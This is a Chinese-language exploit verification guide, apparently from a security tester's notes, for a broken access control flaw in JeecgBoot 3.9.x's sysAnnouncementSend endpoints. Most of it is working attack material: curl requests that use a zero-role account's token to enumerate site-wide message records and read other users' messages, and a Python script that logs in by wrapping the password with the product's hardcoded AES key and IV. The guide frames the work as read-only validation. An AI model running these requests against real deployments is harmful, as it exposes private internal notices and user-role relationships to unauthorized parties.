# JeecgBoot 3.9.x /sys/sysAnnouncementSend 越权读全站消息发送记录（BFLA + 缺失归属校验）

上游：GHSA-63v7-3c98-c3mj（公告日期 2026-10-13）
修复方式（源码对照 SysAnnouncementSendController.java，注释 `date:20261013 for：【安全 GHSA-63v7-3c98-c3mj】`）：
- `list` / `add` / `queryById` —— **整体注释停用**（post-patch 访问应回 126B「路径不存在」）
- `getOne` —— 增加**归属校验**（post-patch 读他人记录应回「无权查看该消息」）
- `edit` —— 增加本人校验

线上构建早于该提交 → 三叶全部按补丁前行为响应。

## 前置条件
1. 任意一枚有效的 `sys_user` 会话 `X-Access-Token`。**零角色账号即可**（不需要任何菜单权限）。
   现场做法：用已有的 admin 级 token `POST /sys/user/add` 建一个零角色账号，用完删除。
2. 脚本化登录需要先做口令信封：`GET /sys/getEncryptedString` 返回 `{"result":{"key":"...","iv":"..."}}`（**硬编码出厂值，全实例相同**，详见 kb:jeecgboot-getencryptedstring-anon-hardcoded-aes-key-iv），口令按 AES-128-CBC/PKCS7 + base64 加密后再 `POST /sys/mLogin`。
3. API 前缀不要猜：从 `GET /_app.config.js` 的 `VITE_GLOB_API_URL` 取（常规 `/jeecgboot`，猜 `/jeecg-boot` 会命中 SPA 兜底）。
4. 直连：挂系统代理时必须 `curl --noproxy '*'` / `requests.Session().trust_env=False`，否则代理页会造出假 200。

## 复现步骤（只读，四发定性）

```bash
H='https://<HOST>'; P='<PREFIX>'          # 例 https://admin.example.com + /jeecgboot
T='<X-Access-Token>'                      # 零角色会话 token
C=(--noproxy '*' -sk --max-time 20)

# 0) 阴性对照：确认前缀/路由真实（应 200 且约 126 字节「路径不存在」）
curl "${C[@]}" -w '\n[%{http_code} %{size_download}]\n' "$H$P/sys/sysAnnouncementSend/zz_nosuch_leaf"

# 1) 列全站消息发送记录（关键：total 非 0，且 records[].userId 是别人）
curl "${C[@]}" -w '\n[%{http_code} %{size_download}]\n' \
  "$H$P/sys/sysAnnouncementSend/list?pageNo=1&pageSize=2" -H "X-Access-Token: $T"
#   → 200 {"code":0,"result":{"total":4822,"records":[
#        {"id":"2110496014624452610","anntId":"2110496014548955138","userId":"e9ca23d6...（admin）"},...]}}

# 2) 读他人消息正文（sendId 取自上一步 records[].id，不属于调用者）
curl "${C[@]}" -w '\n[%{http_code} %{size_download}]\n' \
  "$H$P/sys/sysAnnouncementSend/getOne?sendId=2111722811231862786" -H "X-Access-Token: $T"
#   → 200 {"code":200,"result":{"userId":"2111233872888889345",
#        "titile":"您已被运营审计从null中移除。","msgContent":"您已被 运营审计 从 null中移除。"}}

# 3) queryById 同样未按修复停用
curl "${C[@]}" -w '\n[%{http_code} %{size_download}]\n' \
  "$H$P/sys/sysAnnouncementSend/queryById?id=2111722811231862786" -H "X-Access-Token: $T"
#   → 200 {"code":200,"result":{"userId":"2111233872888889345",...}}
```

## 口令信封 / 取 token（python 版本）

```python
import base64, json, requests
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

s = requests.Session(); s.trust_env = False
H, P = "https://<HOST>", "<PREFIX>"

ki = s.get(f"{H}{P}/sys/getEncryptedString", verify=False, timeout=20).json()["result"]
key, iv = ki["key"].encode(), ki["iv"].encode()

pad = padding.PKCS7(128).padder()
data = pad.update(b"<PASSWORD>") + pad.finalize()
enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
pw = base64.b64encode(enc.update(data) + enc.finalize()).decode()

r = s.post(f"{H}{P}/sys/mLogin", verify=False, timeout=20,
           json={"username": "<LOWUSER>", "password": pw}).json()
token = r["result"]["token"]
```

## 判据（三条都要满足才算成立）
| 检查 | 期望 |
|---|---|
| `list` | `code==0` 且 `result.total > 0`，`records[].userId` 明显不属于调用者 |
| `getOne?sendId=<他人 id>` | `code==200`，`result.userId != 自己的 userId`，含 `titile`/`msgContent` |
| `queryById?id=<同一 id>` | `code==200` 返回同一条记录 |
| 阴性对照 | `/<随机串>` → 200 + 约 126B「路径不存在」（证明不是 SPA 回落） |

## 失败时的常见原因
- **401 / 93B「token为空!」**：没有带 `X-Access-Token`，或 token 过期（重新 mLogin）。
- **200 / 126B「路径不存在」**：① 前缀猜错（去 `/_app.config.js` 取 `VITE_GLOB_API_URL`）；② 已打补丁——`list`/`queryById` 被整体停用后就是这个形态，此时属**阴性**结论。
- **`getOne` 回「无权查看该消息」**：已打补丁的归属校验生效，同样属阴性。
- **`mLogin` 报用户名或密码错误**：口令未做 AES 信封，或 key/iv 取自另一实例（本例虽是出厂固定值，仍建议每次现场取）。
- **本地挂代理出现可疑 200**：用 `--noproxy '*'` 或 `trust_env=False` 重打，对照响应字节数。

## 影响与定性
- 读：泄露全站消息发送记录（记录 id / 公告 id / 用户 id 全量可枚举，4822 条量级）+ 任意他人消息正文。正文常见内容为「您已被 <角色> 从 <组织> 中移除」这类运营/组织变更通知，属内部信息，配合用户 id 可做人物-角色关系推断。
- 写：该补丁同时停用 `add`，未打补丁时 `add` 亦可写 → 属数据篡改面，但本条验证只做了读。
- 定级 medium：需登录态，不比未授权，但零角色即通、且可直接枚举全站。

## 红线
只读验证。不要调 `add`/`edit`/`delete`；临时创建的零角色账号验证完必须删除（`DELETE /sys/user/delete?id=<id>`，回读 `total=0` 确认）。